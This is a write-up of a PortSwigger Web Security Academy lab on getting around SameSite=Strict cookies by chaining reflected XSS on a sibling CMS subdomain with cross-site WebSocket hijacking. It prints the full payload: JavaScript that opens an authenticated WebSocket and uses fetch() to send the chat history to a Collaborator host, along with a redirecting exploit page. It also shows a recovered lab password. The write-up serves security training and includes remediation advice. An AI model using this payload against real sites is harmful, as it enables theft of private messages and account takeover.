# Lab: SameSite Strict Bypass via Sibling Domain

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Category:** CSRF, Cross-Site WebSocket Hijacking (CSWSH), SameSite Cookies, Reflected XSS  
**Status:** Credentials successfully recovered; final account login is the last validation step.

---

## 1. Vulnerability Overview

This lab demonstrates how an attacker can bypass a `SameSite=Strict` cookie restriction by chaining a reflected XSS vulnerability on a sibling subdomain with Cross-Site WebSocket Hijacking (CSWSH).

The main application contains a live chat feature that communicates through a WebSocket endpoint:

`/chat`

The WebSocket server accepts connections authenticated using the application's session cookie. After receiving a `READY` message, the server returns the user's chat history.

The initial investigation revealed that a direct WebSocket connection from an external exploit server did not provide the authenticated chat history because the browser did not send the Strict SameSite session cookie in that cross-site context.

Further investigation revealed a sibling CMS subdomain through a static JavaScript resource's response headers.

The CMS login page contained a reflected XSS vulnerability in its `username` parameter. Because the CMS and the main application shared the same site, JavaScript executing on the CMS sibling domain could establish a WebSocket connection to the main application while the browser included the authenticated session cookie.

This allowed the attacker to retrieve the victim's chat history and forward the messages to Burp Collaborator.

The chat history contained Carlos's credentials in plaintext.

### Main Attack Chain

1. Identify the WebSocket endpoint and understand its message protocol.
2. Confirm that the `READY` message triggers chat history retrieval.
3. Attempt a direct CSWSH connection from the exploit server.
4. Investigate why the authenticated session is not available.
5. Identify the sibling CMS domain from response headers.
6. Discover and verify reflected XSS on the CMS login page.
7. Convert the XSS request from POST to GET.
8. Chain the XSS with the WebSocket connection.
9. Exfiltrate the chat history to Burp Collaborator.
10. Recover the credentials and use them to access the target account.

---

## 2. Source & Sink Identification

### 2.1 WebSocket Authentication

The main application used the following endpoint:

```http
GET /chat HTTP/2
Host: MAIN-LAB-ID.web-security-academy.net
Upgrade: websocket
Connection: Upgrade
Cookie: session=SESSION-VALUE
```

The session cookie authenticated the WebSocket connection.

No application-level CSRF token was observed in the handshake and request flow that was inspected.

### 2.2 XSS Source

The vulnerable input was the `username` parameter on the CMS login endpoint.

```text
/login?username=USER_INPUT&password=password
```

The application reflected this parameter in the login error message.

### 2.3 XSS Sink

The server inserted the user-controlled username directly into an HTML response without proper output encoding.

Observed response:

```html
<p>Invalid username: <script>alert(1)</script></p>
```

The browser interpreted the injected script as executable HTML rather than ordinary text.

### 2.4 Data Exfiltration Source and Sink

The WebSocket message handler received the server's chat messages:

```javascript
ws.onmessage = function(event) {
    // event.data contains the received WebSocket message
};
```

The received data was forwarded through an HTTP POST request to Burp Collaborator.

```javascript
fetch('https://COLLABORATOR-DOMAIN', {
    method: 'POST',
    mode: 'no-cors',
    body: event.data
});
```

---

## 3. Vulnerable Code Analysis

### 3.1 WebSocket Behavior

The live chat feature used WebSocket communication.

When the browser established a connection, it sent:

```text
READY
```

The server responded with chat-related messages, including previous conversation history.

Observed examples:

```json
{"user":"You","content":"hi"}
```

```json
{"user":"CONNECTED","content":"-- Now chatting with Hal Pline --"}
```

This behavior was important because the server provided chat history after the client sent a predictable initialization message.

An attacker who could establish an authenticated WebSocket connection could potentially access the same messages.

### 3.2 Reflected XSS

The CMS login page reflected the submitted username in its error response.

Conceptual vulnerable implementation:

```javascript
response = "<p>Invalid username: " + username + "</p>";
```

The input was not safely encoded before being inserted into the HTML response.

As a result, HTML and JavaScript supplied through the username parameter could execute in the browser.

The application should have treated the username as untrusted text.

---

## 4. Proof of Concept (PoC)

### Step 1: Identify the WebSocket Endpoint

Opened the live chat feature and inspected the traffic in:

`Burp Suite → Proxy → HTTP history`

Identified the following handshake:

```http
GET /chat HTTP/2
Host: MAIN-LAB-ID.web-security-academy.net

Upgrade: websocket
Connection: Upgrade

Cookie: session=SESSION-VALUE
```

**Observation:**

The WebSocket connection used the application's session cookie for authentication.

### Step 2: Inspect WebSocket Messages

Navigated to:

`Burp Suite → Proxy → WebSockets history`

Observed the `READY` message after the chat application initialized its WebSocket connection.

The server returned messages containing the chat history and connection information.

**Reason for investigation:**

The purpose was to determine whether the server exposed sensitive historical data after a predictable WebSocket initialization message.

### Step 3: Build an Initial CSWSH PoC

Created a JavaScript WebSocket client on the provided exploit server.

```javascript
var ws = new WebSocket(
    'wss://MAIN-LAB-ID.web-security-academy.net/chat'
);

ws.onopen = function() {
    ws.send("READY");
};

ws.onmessage = function(event) {
    fetch('https://COLLABORATOR-DOMAIN', {
        method: 'POST',
        mode: 'no-cors',
        body: event.data
    });
};
```

**Payload behavior:**

- `new WebSocket()` establishes a connection to the chat endpoint.
- `ws.onopen` executes after the connection is established.
- `ws.send("READY")` initializes the chat session.
- `ws.onmessage` receives messages from the server.
- `fetch()` forwards the received messages to Burp Collaborator.

**Observed result:**

Burp Collaborator received a POST request containing:

```json
{"user":"CONNECTED","content":"-- Now chatting with Hal Pline --"}
```

This confirmed that the JavaScript could receive WebSocket messages and forward them to Collaborator.

However, this result alone did not demonstrate access to the victim's authenticated chat history.

### Step 4: Investigate SameSite=Strict

Inspected the main application's session cookie.

The cookie had:

```text
SameSite=Strict
```

A direct connection initiated from the external exploit server was cross-site.

Therefore, the browser did not provide the main application's authenticated session cookie in that context.

**Important finding:**

The initial PoC demonstrated WebSocket communication, but it did not establish the required authenticated victim session.

This explained why the initial connection returned a connection notification instead of the useful authenticated chat history.

### Step 5: Identify the Sibling Domain

Returned to Burp HTTP History and inspected the responses of static JavaScript resources.

Found the following response header:

```http
HTTP/1.1 200 OK
Content-Type: application/javascript; charset=utf-8

Access-Control-Allow-Origin: https://cms-LAB-ID.web-security-academy.net
```

This revealed the CMS sibling domain.

Opened the discovered domain in the browser.

The CMS contained a login page at:

```text
https://cms-LAB-ID.web-security-academy.net/login
```

**Reason for investigation:**

The sibling domain was particularly interesting because it had the same registrable domain as the main application.

Different subdomains can be different origins while still being considered same-site by the browser.

The CORS response header was used as a discovery clue, not as the cause of the WebSocket vulnerability.

### Step 6: Test for Reflected XSS

Inspected the CMS login form.

Submitted the following value as the username:

```html
<script>alert(1)</script>
```

The resulting request was:

```http
POST /login HTTP/2
Host: cms-LAB-ID.web-security-academy.net

Content-Type: application/x-www-form-urlencoded

username=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&password=password
```

The response contained:

```html
<section>
    <p>Invalid username: <script>alert(1)</script></p>
    <form method="POST" action="/login">
        <label>Username</label>
        <input required="" type="username" name="username"/>
        <label>Password</label>
        <input required="" type="password" name="password"/>
        <button type="submit">Log in</button>
    </form>
</section>
```

The browser executed the JavaScript and displayed the alert.

**Finding:**

The `username` parameter was reflected into the HTML response without proper output encoding, resulting in reflected XSS.

### Step 7: Convert POST to GET

The initial reflected XSS was triggered through a POST request.

For the final attack, the vulnerable URL needed to be accessible through a normal browser navigation.

Used Burp Repeater:

1. Sent the POST request to Repeater.
2. Right-clicked the request.
3. Selected `Change request method`.
4. The request was converted into GET.

Resulting request:

```http
GET /login?username=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&password=password HTTP/2
Host: cms-LAB-ID.web-security-academy.net
```

The server still reflected the input:

```html
<p>Invalid username: <script>alert(1)</script></p>
```

Copied the URL into the browser and tested it directly.

The alert executed successfully.

**Conclusion:**

The reflected XSS could be triggered through a GET request, making it suitable for browser-based exploit delivery.

### Step 8: Combine Reflected XSS with CSWSH

Reused the initial WebSocket PoC.

The WebSocket JavaScript was URL-encoded so it could be supplied through the vulnerable `username` parameter.

The injected script performed the following operations:

```javascript
var ws = new WebSocket(
    'wss://MAIN-LAB-ID.web-security-academy.net/chat'
);

ws.onopen = function() {
    ws.send("READY");
};

ws.onmessage = function(event) {
    fetch('https://COLLABORATOR-DOMAIN', {
        method: 'POST',
        mode: 'no-cors',
        body: event.data
    });
};
```

Created the final Exploit Server HTML body:

```html
<!DOCTYPE html>
<html>
<body>
<script>
window.location.href =
"https://cms-LAB-ID.web-security-academy.net/login?username=URL-ENCODED-WEBSOCKET-SCRIPT&password=password";
</script>
</body>
</html>
```

Replaced the placeholder with the URL-encoded WebSocket script.

**Execution flow:**

1. The victim visits the exploit server.
2. The exploit page redirects the victim's browser to the CMS login URL.
3. The CMS reflects the injected JavaScript through the username parameter.
4. The browser executes the WebSocket JavaScript on the CMS sibling domain.
5. The JavaScript connects to the main application's `/chat` endpoint.
6. Because the CMS and main application are same-site, the browser can include the main application's Strict SameSite session cookie.
7. The WebSocket server accepts the authenticated connection.
8. The script sends `READY`.
9. The server returns the chat history.
10. The script forwards the received messages to Burp Collaborator.

### Step 9: Inspect Burp Collaborator

After testing the final payload, opened:

`Burp Suite → Collaborator → Poll now`

Inspected the incoming POST requests.

The Collaborator received chat messages, including:

```json
{
    "user": "Hal Pline",
    "content": "No problem carlos, it&apos;s 6wrpezw6ty9phlesovaw"
}
```

The HTML entity `&apos;` represents an apostrophe.

Decoded message:

```text
No problem carlos, it's 6wrpezw6ty9phlesovaw
```

Recovered credentials:

```text
Username: carlos
Password: 6wrpezw6ty9phlesovaw
```

The credentials were already present in the victim's chat history. They were not discovered through brute force or password extraction from a database.

---

## 5. Payload Breakdown

### 5.1 WebSocket Connection

```javascript
var ws = new WebSocket(
    'wss://MAIN-LAB-ID.web-security-academy.net/chat'
);
```

Creates a WebSocket connection to the main application.

### 5.2 Send READY

```javascript
ws.onopen = function() {
    ws.send("READY");
};
```

Sends the application's expected initialization message after the connection opens.

### 5.3 Receive Chat Messages

```javascript
ws.onmessage = function(event) {
    // Process server messages
};
```

Receives messages sent by the WebSocket server.

### 5.4 Exfiltrate Messages

```javascript
fetch('https://COLLABORATOR-DOMAIN', {
    method: 'POST',
    mode: 'no-cors',
    body: event.data
});
```

Forwards each received WebSocket message to the Collaborator server.

`no-cors` allows the browser to make the outbound request without requiring JavaScript access to the response. It does not itself bypass the SameSite cookie restriction.

### 5.5 Redirect to the Vulnerable CMS Endpoint

```javascript
window.location.href =
"https://cms-LAB-ID.web-security-academy.net/login?username=ENCODED-PAYLOAD&password=password";
```

Navigates the browser to the CMS endpoint so the reflected XSS can execute.

---

## 6. Attack Flow

```text
Attacker
   |
   v
Exploit Server
   |
   | Redirect victim to CMS URL
   v
CMS Sibling Domain
   |
   | Reflected XSS executes
   v
Injected WebSocket JavaScript
   |
   | WebSocket handshake
   v
Main Application /chat
   |
   | Browser includes authenticated session
   v
WebSocket Server
   |
   | READY message
   v
Authenticated Chat History
   |
   | HTTP POST requests
   v
Burp Collaborator
   |
   | Recover credentials
   v
Carlos Account Access
```

---

## 7. Impact

The vulnerability chain allowed an attacker to access an authenticated user's WebSocket chat history without directly knowing the victim's session token.

The potential impact included:

- Unauthorized access to private chat messages.
- Disclosure of sensitive information shared in conversations.
- Exposure of plaintext credentials stored in chat messages.
- Account takeover when recovered credentials were valid for the target account.

In this lab, the chat history contained Carlos's login credentials.

The combination of the vulnerabilities demonstrated a path from reflected XSS on a sibling domain to unauthorized authenticated data access.

---

## 8. Remediation

### 8.1 Proper WebSocket Origin Validation

The WebSocket server should validate the `Origin` header during the handshake.

Only explicitly trusted application origins should be accepted.

Do not rely on SameSite cookies as the only CSRF protection for WebSocket connections.

### 8.2 Implement WebSocket CSRF Protection

Use a session-bound, unpredictable CSRF token during WebSocket establishment.

The server should validate the token before accepting the authenticated connection.

### 8.3 Fix Reflected XSS

Never insert untrusted user input directly into HTML.

Use context-aware output encoding and safe templating.

For HTML text contexts, special characters must be encoded correctly.

### 8.4 Protect Chat History

The server must verify that each user is authorized to access the requested chat history.

Avoid returning unnecessary sensitive data when initializing a WebSocket connection.

### 8.5 Never Store Passwords in Chat Messages

Plaintext passwords and other authentication secrets should never be shared or stored in chat history.

Use proper credential management and secure authentication mechanisms.

### 8.6 Use SameSite as Defense in Depth

SameSite cookies are useful browser-side protection, but they should not replace server-side CSRF validation and Origin checking.

---

## 9. Key Learning Points

1. **WebSocket Handshake Investigation:** WebSocket connections begin with an HTTP handshake, which can be investigated using Burp HTTP History.

2. **WebSocket Message Analysis:** Understanding application-specific messages such as `READY` can reveal how the server initializes connections and returns data.

3. **CSWSH:** An attacker may abuse authenticated WebSocket connections to send messages and retrieve server responses.

4. **SameSite vs Same-Origin:** Two different subdomains can be cross-origin but same-site.

5. **SameSite Strict Limitation:** Strict cookies do not necessarily protect an application against requests initiated from a same-site sibling domain.

6. **Sibling Domain Enumeration:** Response headers and static resources can reveal related subdomains that expand the application's attack surface.

7. **Reflected XSS Investigation:** User-controlled input reflected into an HTML response without proper encoding can execute JavaScript.

8. **POST-to-GET Testing:** Converting a POST-based XSS to GET can make the vulnerability usable through a normal browser navigation.

9. **Vulnerability Chaining:** A reflected XSS vulnerability on a sibling domain can be combined with a WebSocket vulnerability to bypass an expected SameSite restriction.

10. **Sensitive Data Exposure:** An application may unintentionally expose sensitive information through WebSocket initialization or chat history responses.

11. **Data Exfiltration:** Burp Collaborator can help verify outbound HTTP interactions and investigate data returned by an authorized test payload.

12. **Real-World Testing Methodology:** Do not stop after identifying one vulnerability. Investigate related features, authentication mechanisms, sibling domains, and the relationship between different weaknesses.

---

## 10. Final Takeaway

The most important lesson from this lab is that SameSite cookie protection should not be treated as a complete defense against CSRF or WebSocket hijacking.

Although the main application used `SameSite=Strict`, an attacker could execute JavaScript from a vulnerable sibling domain that belonged to the same site.

By combining that reflected XSS with the application's WebSocket behavior, it was possible to establish an authenticated connection and retrieve private chat history.

The attack was not based on a single vulnerability. It required understanding how multiple browser and application security mechanisms interacted.

**The key skill developed in this lab was vulnerability chaining through systematic investigation rather than relying on a single payload or automated scanner.**
